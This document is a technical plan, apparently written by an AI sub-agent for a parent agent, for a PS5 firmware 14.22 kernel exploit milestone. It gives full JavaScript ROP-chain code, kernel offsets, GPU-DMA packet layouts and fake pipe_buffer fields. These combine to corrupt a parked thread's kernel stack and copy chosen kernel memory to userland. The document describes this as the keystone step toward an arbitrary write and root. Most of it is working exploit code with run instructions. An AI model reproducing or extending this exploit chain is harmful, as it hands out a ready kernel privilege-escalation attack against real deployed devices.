# FloodWrite addressable READ — minimal milestone (prove copying a CHOSEN kernel qword to userland)

**Target:** `14.22/kernel.elf`, base `0xffffffff80210000`, `.text` delta 0 vs 14.00. READ-ONLY static RE; parent
implements + drives the console. Probe: `galberik-userland/document/en/ps5/src/poc/dce_cap62.js`.
All kernel VAs are full static `0xffffffff80……`; **live = static + `SLIDE`** (`SLIDE = K = r15_leak − GUARD_UNSLID`).

---

## VERDICT (confidence: HIGH)

> The validated fake-`pipe_buffer` primitive (finding-pipe-arb-primitive.md + finding-pipe-wake-isolation.md)
> yields an **addressable arbitrary kernel READ** with **three GPU-DMA writes + one `close()`**, reusing the
> BATCH1 recon frame. The minimal proof reads **pipe_read's own prologue** at `0xffffffff80a10250 + SLIDE`
> into a fixed userland buffer `RDBUF`; the landed parked thread copyouts it, every other reader EOF-returns 0
> (isolation), and `read64(RDBUF)` in `poc_main` must equal the slide-invariant code qword
> **`0x56415741e5894855`**. No RIP control, no ROP, no `IF=0` window → survival-safe.

The whole READ machinery lives in **BATCH2 (`poc_run2`)** — a small per-pass JS plan — leaving BATCH1
(`poc_run`) as the already-proven park+spray+GPU-read recon. This split is the per-pass leanness the
PCBLAND-OOM blocker needs: BATCH1 never grows, BATCH2 adds ~30 `st()` ops + 3 submits + 1 close.

---

## 0. Preconditions / config

- **`PCBLAND = true`** — park blocks directly in `pipe_read` (the `read(PIPEFD,rdbuf,N)` park), rbx = rpipe.
- **`PCBWRITE = true`** — keeps the WBUF/CMDW/CMDW2 mmaps **and** the `LATEGPUW` `mprotect(P, SZ, GPU_W)` flip
  in BATCH1 (line 408; `… || PCBWRITE`), so BATCH2's writes to `P` land on the reclaimed kstack.
- **New `FLOODREAD = true`** — gates the BATCH2 READ branch below.
- **Banked same-boot slide** (`SLIDE ≠ 0`, from a prior load's `F12SLIDE` → `localStorage['ps5slide']`).
  `CHOSEN_VA = 0xffffffff80a10250n + SLIDE`; required because KASLR slides `.text`. The *expected content*
  is slide-invariant, so the proof needs no predicted pointer. `PCBLAND` forcing `DOFIRE=false` is irrelevant —
  `FLOODREAD` is its own gate and does not need `DOFIRE`.

### mmap additions (BATCH1, `poc_run`)
Add `RDBUF` and widen the WBUF/CMDW guard to include `FLOODREAD`:

```js
const RDBUF = 0x600c00000n;                       // fixed, CPU+GPU mapped copyout landing (JS-readable across passes)
// line ~212 guard:
if (WRITEPATH || FIRE || TERMTEST || FLOODREAD) {  // was: WRITEPATH || FIRE || TERMTEST
  c.push(sc(SYSCALL.mmap, [WBUF,  0x4000, PROT_RW | GPU_R,         MAP_ANON|MAP_PRIVATE|MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [CMDW,  0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON|MAP_PRIVATE|MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON|MAP_PRIVATE|MAP_FIXED, -1, 0]));
  …
}
c.push(sc(SYSCALL.mmap, [RDBUF, 0x4000, PROT_RW, MAP_ANON|MAP_PRIVATE|MAP_FIXED, -1, 0]));  // copyout target
// LATEGPUW flip already fires for PCBWRITE (line 408); optionally add `|| FLOODREAD` for clarity.
```

### park change (BATCH1 PCBLAND branch, line ~332)
Land the parked `read()` in the fixed `RDBUF` and size it `== cnt` for the single-shot exit:

```js
// was: const rdbuf = park + 0x340;  push(pop_rdx); push(0x100n);
const rdbuf = Number(RDBUF);                       // fixed VA, same across passes, read in poc_main
push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD));    // rfd (empty pipe, writer open => blocks in pipe_read)
push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.read));
push(BigInt(t2.pop_rsi)); push(rdbuf);             // buf = RDBUF
push(BigInt(t2.pop_rdx)); push(0x40n);             // len = 0x40 == planted cnt => single copyout, clean exit
push(BigInt(t2.syscall_wrapper));
// … then the existing re-park select(0,…) forever tail (unchanged)
```

All 128 threads `read(9, RDBUF, 0x40)` and block. Only the **landed** thread copyouts (isolation §2 of
finding-pipe-wake-isolation.md); the other 127 see real `cnt=0 + PIPE_EOF` → `read()` returns 0, never touching
`RDBUF`. No clobber race.

---

## 1. `locate_pipe_frame()` — factored from locator B (runs as JS at the top of the BATCH2 READ branch)

`poc_run2` executes at pass 3, **after** BATCH1 GPU-read `P → DST`, so `DST` holds the pristine frame. Read it
with the same `qq/bb` helpers already defined in `poc_run2` (`d = Number(DST)`). Returns everything the writes
need; **no hardcoded `0x36a8`** — fully self-locating.

```js
function locate_pipe_frame(bb) {
  const M = 0xffffffffffffffffn;
  const heap = (p) => (p >> 48n) === 0xffffn && ((p >> 40n) & 0xffn) >= 0x80n && ((p >> 40n) & 0xffn) <= 0x9fn;
  const ksk  = (p) => p >= 0xffffff8000000000n && p < 0xffffffa000000000n;
  // (a) rbx cell: pipe_read msleep priority qword 0x0000104c_00000000 at F; cell = F+0x20, validated [F+8]==[F+0x20]==rpipe heap-ptr
  const FLAGS = 0x0000104c00000000n;
  let Foff = -1;
  for (let o = 0; o + 0x28 <= DMALEN; o += 8) {
    if (bb(o) === FLAGS) { const rp = bb(o + 0x20); if (bb(o + 0x08) === rp && heap(rp)) { Foff = o; break; } }
  }
  if (Foff < 0) return null;
  const rp = bb(Foff + 0x20);                       // REAL rpipe == pipepair base (self-ref) == plant for fake+0xe8
  // (b) pageBase: consensus saved-rbp/kstack chain (>=3 monotone links), most-agreed pb
  const kps = [];
  for (let o = 0; o + 8 <= DMALEN; o += 8) { const v = bb(o); if (ksk(v)) kps.push([o, v]); }
  const tally = new Map();
  for (let i = 0; i < kps.length; i++) for (let j = 0; j < kps.length; j++) {
    const pb = (kps[i][1] - BigInt(kps[j][0])) & M; let cur = kps[i][1], steps = 0;
    for (; steps < 6; steps++) { const no = Number((cur - pb) & M); if (no < 0 || no + 8 > DMALEN) break;
      const nx = bb(no); if (!ksk(nx) || (nx & M) <= (cur & M)) break; cur = nx; }
    if (steps >= 3) { const k = pb.toString(); const e = tally.get(k) || [pb, 0]; e[1]++; tally.set(k, e); }
  }
  let pageBase = 0n, agree = 0;
  for (const [, e] of tally) if (e[1] > agree) { pageBase = e[0]; agree = e[1]; }
  if (pageBase === 0n) return null;
  const fakeKVA   = (pageBase + 0x1000n) & M;        // kernel sees the fake pipe here (GPU VA P+0x1000)
  const targetGVA = P + BigInt(Foff) + 0x20n;        // GPU VA of the rbx cell (write B dst)
  return { Foff, pageBase, rp, fakeKVA, targetGVA, agree };
}
```

---

## 2. GPU-WRITE A — plant the fake `pipe_buffer` at `P+0x1000` (kernel sees `fakeKVA = pageBase+0x1000`)

Build the fake pipe in `WBUF` with `st()` ROP stores (`write64` cannot reach `WBUF` — outside the stage arena).
**Zero `WBUF[0..0x100)` first** (it holds the BATCH1 sentinel/ENTRY), then set the fields. Byte layout
(finding-pipe-arb-primitive.md §1 ARB-READ table):

| off | field | qword value (`st(WBUF+off, …)`) |
|----|----|----|
| `+0x00` | cnt=0x40, in=0 | `0x0000000000000040n` |
| `+0x08` | out=0, size=0x4000 | `0x0000400000000000n` |
| `+0x10` | buffer = **CHOSEN_VA** | `0xffffffff80a10250n + SLIDE` |
| `+0x18` | object | `0n` |
| `+0x20…+0xe0` | (selinfo/knlist/sigio/peer…) | `0n` (all) |
| `+0xe8` | pipe_pair = **real rpipe** | `rp` (from locate; self-ref, satisfies the mtx gate §4) |
| `+0xf0` | state=0, busy=1 | `0x0000000100000000n` |

Non-zero writes (everything else is the zero-fill):

```js
for (let i = 0; i < 0x100; i += 8) c.push(st(WBUF + BigInt(i), 0n));   // scrub BATCH1 residue
c.push(st(WBUF + 0x00n, 0x0000000000000040n));            // cnt=0x40 | in=0
c.push(st(WBUF + 0x08n, 0x0000400000000000n));            // out=0   | size=0x4000
c.push(st(WBUF + 0x10n, (0xffffffff80a10250n + SLIDE) & M)); // buffer = CHOSEN_VA (pipe_read prologue, slid)
c.push(st(WBUF + 0xe8n, loc.rp));                         // pipe_pair = REAL rpipe (mtx-unlock owner gate)
c.push(st(WBUF + 0xf0n, 0x0000000100000000n));            // state=0 | busy=1
```

**CMDW packet** (mirror the sentinel plant, `header`/`dmah` already in scope):

```js
c.push(st(CMDW + 0x00n, (dmah << 32n) | header));         // = 0x8c00c000c0055002n
c.push(st(CMDW + 0x08n, WBUF));                           // src
c.push(st(CMDW + 0x10n, P + 0x1000n));                    // dst (kernel sees pageBase+0x1000 = fakeKVA)
c.push(st(CMDW + 0x18n, 0x100n));                         // len = 0x100 bytes (covers 0x00..0xf8)
```

Frame `0x1000` is below the sleep rsp (~`0x35xx`) → **never read by the thread until the wake** → planting it
pre-wake is behavior-neutral and already proven (PCBWRITE sentinel at `P+0x1000`).

---

## 3. GPU-WRITE B — corrupt the rbx cell `frame[Foff+0x20]` → `fakeKVA`

Write the 8-byte `fakeKVA` into the located cell. Stage the source qword in a WBUF scratch cell:

```js
c.push(st(WBUF + 0x100n, loc.fakeKVA));                   // src qword = pageBase+0x1000
c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));        // = 0x8c00c000c0055002n
c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));                 // src = &fakeKVA
c.push(st(CMDW2 + 0x10n, loc.targetGVA));                 // dst = P + Foff + 0x20  (= the parked thread's saved rbx)
c.push(st(CMDW2 + 0x18n, 8n));                            // len = 8
```

On wake, `_sleep`'s epilogue `pop rbx ← [frame Foff+0x20]` loads `fakeKVA`; the return address at
`[frame Foff+0x28]` is **untouched** (survival §3). Only this one qword is corrupted.

---

## 4. CHOSEN_VA & the proof qword

`CHOSEN_VA = 0xffffffff80a10250 + SLIDE` = **pipe_read's prologue**. Disassembly (`14.22/kernel.elf`, `.text`
delta 0 vs 14.00):

```
0xffffffff80a10250: 55              push rbp
0xffffffff80a10251: 48 89 e5        mov  rbp, rsp
0xffffffff80a10254: 41 57           push r15
0xffffffff80a10256: 41 56           push r14          ; bytes 00..08 = 55 48 89 e5 41 57 41 56
```

First qword (LE) = **`0x56415741e5894855`** — a fixed code pattern, **slide-invariant**, so the proof
compares against a constant and needs no leaked-pointer prediction. (A `.data` qword would also work but its
value is not slide-invariant; `.text` is the clean choice.) `.text` is kernel-readable, so `copyout` of it is
valid.

---

## 5. WAKE + dwell — `close(wfd)` EOF broadcast (NOT `write`)

The PCBLAND park blocks in `pipe_read` on the **empty** real pipe. The wake **must** be `close(PIPEFD+1)`
(= `close(wfd)` → `pipeclose` → `P->pipe_state |= PIPE_EOF` @`0x80a12166`, then `wakeup(rpipe)` @`0x80a12171`),
**not** `write(wfd,…)`. EOF is what makes the 127 non-landed readers return 0 without copyout (real `cnt=0` +
`PIPE_EOF` → `js 0x80a1061b`); a `write` would push real data (`cnt=1`) and race 127 copyouts into the shared
`RDBUF`. Submit the two writes, GPU-settle (DMA is async — the doorbell returns before the DMA lands), then wake:

```js
c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 100000000n));  // 100ms >> GPU ring exec
c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                              // settle: both writes land on the kstack
c.push(sc(SYSCALL.close, [PIPEFD + 1]));                                // EOF wake: landed thread copyouts; others EOF-return 0
c.push(st(TSBUF + 0x08n, 300000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // 300ms dwell: let copyout complete
```

Landed thread: `_sleep` re-locks the **real** `pp_mtx` (owner = curthread, because `fake+0xe8 = rp`), epilogue
`pop rbx → fakeKVA`, returns into `pipe_read 0x80a105b7`; loop body sees fake `cnt=0x40>0` →
`PIPE_UNLOCK(real) → uiomove(CHOSEN_VA, 0x40, uio=copyout) → PIPE_LOCK(real)`; `cnt→0, resid→0` →
`jz 0x80a10618` → final `PIPE_UNLOCK(real)` → `ret` → `read()` returns `0x40` bytes of `CHOSEN_VA` into
`RDBUF`. Thread alive, console alive.

---

## 6. Submit mechanics (BATCH2 `poc_run2` READ branch — full plan)

Place this branch **before** the existing `if (PCBWRITE)` sentinel branch in `poc_run2`:

```js
if (FLOODREAD) {
  const t  = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args }, extra || {});
  const st = (addr, val)       => ({ rax: val, address: t.store_rax, args: [addr] });
  const d  = Number(DST), M = 0xffffffffffffffffn;
  const qq = (o) => { const lo = u32(read32(d + o)), hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8,'0') + lo.toString(16).padStart(8,'0'); };
  const bb = (o) => BigInt('0x' + qq(o));
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  const loc = locate_pipe_frame(bb);
  if (!loc || SLIDE === 0n) { beacon('FLOODREAD', 'ABORT loc=' + (!!loc) + ' SLIDE=0x' + SLIDE.toString(16)); flush_beacons(); return []; }
  beacon('FLOODREAD', 'LOC Foff=0x' + loc.Foff.toString(16) + ' pageBase=0x' + (loc.pageBase & 0xffffffffffffn).toString(16)
       + ' rp=0x' + (loc.rp & 0xffffffffffffn).toString(16) + ' fakeKVA=0x' + (loc.fakeKVA & 0xffffffffffffn).toString(16)
       + ' targetGVA=0x' + loc.targetGVA.toString(16) + ' agree=' + loc.agree); flush_beacons();

  const mkib = (cb) => { const ibd = malloc(16); write32(ibd+0, 0xc0023f00); write64(ibd+4, cb); write32(ibd+0xc, 7);
                         const a = malloc(16); write32(a+0, 0); write32(a+4, 1); write64(a+8, BigInt(ibd)); return a; };
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const iocW  = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW)]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW2)]);

  const c = [];
  // --- WRITE A: fake pipe image -> WBUF, packet -> CMDW ---
  for (let i = 0; i < 0x100; i += 8) c.push(st(WBUF + BigInt(i), 0n));
  c.push(st(WBUF + 0x00n, 0x0000000000000040n));
  c.push(st(WBUF + 0x08n, 0x0000400000000000n));
  c.push(st(WBUF + 0x10n, (0xffffffff80a10250n + SLIDE) & M));
  c.push(st(WBUF + 0xe8n, loc.rp));
  c.push(st(WBUF + 0xf0n, 0x0000000100000000n));
  c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
  c.push(st(CMDW + 0x08n, WBUF));
  c.push(st(CMDW + 0x10n, P + 0x1000n));
  c.push(st(CMDW + 0x18n, 0x100n));
  // --- WRITE B: fakeKVA -> rbx cell, src in WBUF+0x100, packet -> CMDW2 ---
  c.push(st(WBUF + 0x100n, loc.fakeKVA));
  c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
  c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));
  c.push(st(CMDW2 + 0x10n, loc.targetGVA));
  c.push(st(CMDW2 + 0x18n, 8n));
  // --- submit both (one gc fd forwarded to both arg0), settle, EOF-wake, dwell ---
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                           // plant fake pipe  -> P+0x1000
  c.push(iocW2);                                          // corrupt rbx cell -> P+Foff+0x20
  c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 100000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  c.push(sc(SYSCALL.close, [PIPEFD + 1]));                // EOF wake
  c.push(st(TSBUF + 0x08n, 300000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  return c;
}
```

`pm4_type3_header(0x50,6)` and `dma_data_header()` are file-level; `(dmah<<32)|header = 0x8c00c000c0055002n`
for all three packets (the packet SIZE at `+0x18` is independent of the header `count`).

---

## 7. READBACK + beacon (`poc_main`, after pass 3)

`RDBUF` is CPU-mapped (`PROT_RW`), so `poc_main` reads the copyout directly — no GPU-read needed. Add a small
gated block (and you may skip locator B in `poc_main` for FLOODREAD, since it ran in BATCH2 — keeps `poc_main`
lean):

```js
if (FLOODREAD) {
  const r = Number(RDBUF);
  const lo = u32(read32(r)), hi = u32(read32(r + 4));
  const got = BigInt('0x' + hi.toString(16).padStart(8,'0') + lo.toString(16).padStart(8,'0'));
  const WANT = 0x56415741e5894855n;                       // pipe_read prologue (slide-invariant)
  beacon('FLOODREAD', 'RDBUF[0]=0x' + got.toString(16) + (got === WANT
        ? ' => READ PROVEN: arbitrary kernel READ landed (pipe_read prologue copied to userland)'
        : ' => want 56415741e5894855 (MISS)')); flush_beacons();
}
```

**Proof:** `got === 0x56415741e5894855` ⇒ a chosen kernel VA (`pipe_read+SLIDE`) was copied to userland via the
fake-`pipe_buffer` copyout ⇒ **addressable arbitrary kernel READ confirmed** — the keystone primitive. To read
any other qword, change only `WBUF+0x10` (`buffer = any kernel VA`); everything else is fixed. This same wiring,
swapped to the write park + `pipe_write` copyin (finding-pipe-arb-primitive.md §2, §4 write-park note), gives the
addressable WRITE → root.

---

## 8. Ordering invariants / caveats

- **Pass split (OOM).** BATCH1 (`poc_run`) = park+spray+GPU-read only (unchanged, already PCBLOC-proven).
  BATCH2 (`poc_run2`) = locate + 2 writes + close (~30 `st` + 3 submits). `poc_main` = tiny readback. No single
  pass carries the full machine → per-pass JS stays small.
- **`DST` is pristine at BATCH2.** `locate_pipe_frame` reads the BATCH1 capture; BATCH2's writes hit `P`, not
  `DST`, so the locate is unaffected even if run after. (Do NOT re-GPU-read `P→DST` before locate in BATCH2.)
- **Same landed thread across passes.** Threads re-park forever (select loop); the reclaimed kstack and its
  stale GPU PTE for `P` persist, so `frame[Foff+0x20]` is still that thread's saved rbx at wake. Exactly one
  thread lands (only one saved-rbx sits at `Foff`).
- **`close(wfd)` not `write`.** EOF is mandatory for isolation; a data wake races 127 copyouts into `RDBUF`.
- **`fake+0xe8 = rp` is a hard gate.** `rp` = original `[frame Foff+0x20]` (GPU-read in BATCH1, before any
  overwrite). Wrong value ⇒ post-wake `mtx_unlock` "not owned" panic.
- **Slide.** `CHOSEN_VA` needs the banked `SLIDE`; the EXPECTED qword does not (code bytes). Abort if `SLIDE==0`.
- **`len=0x40 == cnt`** gives the single-shot exit (never re-touches the no-data branch); `0x100` also survives
  (nread>0 breaks) but `0x40` is cleanest.

## Next step
Parent wires `FLOODREAD=true` (+ `PCBLAND`,`PCBWRITE`), banks a slide (one F12 load), then runs the three-pass
load; the `FLOODREAD RDBUF[0]=0x56415741e5894855 => READ PROVEN` beacon closes the keystone READ milestone.
